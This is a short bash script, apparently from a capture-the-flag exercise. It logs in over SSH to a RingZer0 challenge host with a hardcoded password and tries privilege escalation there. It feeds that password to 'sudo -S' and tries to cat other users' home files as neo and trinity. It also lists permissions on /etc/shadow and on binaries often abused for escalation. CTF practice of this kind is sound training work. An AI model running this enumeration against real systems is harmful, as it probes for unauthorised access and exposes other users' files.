#!/usr/bin/env bash
set -u

HOST="challenges.ringzer0ctf.com"
PORT="10089"
USER="morpheus"
PASS="VNZDDLq2x9qXCzVdABbR1HOtz"

remote_cmd='
echo "=== sudo -l with morpheus password ==="
printf "%s\n" "VNZDDLq2x9qXCzVdABbR1HOtz" | sudo -S -l 2>&1 || true
echo "=== sudo as neo/trinity checks ==="
printf "%s\n" "VNZDDLq2x9qXCzVdABbR1HOtz" | sudo -S -u neo /bin/sh -c "echo neo-ok; /bin/cat /home/trinity/* /home/trinity/.* 2>&1" 2>&1 || true
printf "%s\n" "VNZDDLq2x9qXCzVdABbR1HOtz" | sudo -S -u trinity /bin/sh -c "echo trinity-ok; /bin/cat /home/trinity/* /home/trinity/.* 2>&1" 2>&1 || true
echo "=== passwd/shadow perms ==="
ls -l /etc/passwd /etc/shadow /etc/gshadow /etc/group 2>&1 || true
echo "=== check allowed command perms that differ ==="
for f in /usr/bin/id /usr/bin/sed /usr/bin/awk /usr/bin/find /usr/bin/cat /bin/cat /usr/bin/su /bin/su /usr/bin/passwd; do
  ls -l "$f" 2>&1 || true
done
'

sshpass -p "$PASS" ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/tmp/rz_known_hosts \
  -o ConnectTimeout=15 \
  -p "$PORT" "$USER@$HOST" "$remote_cmd"
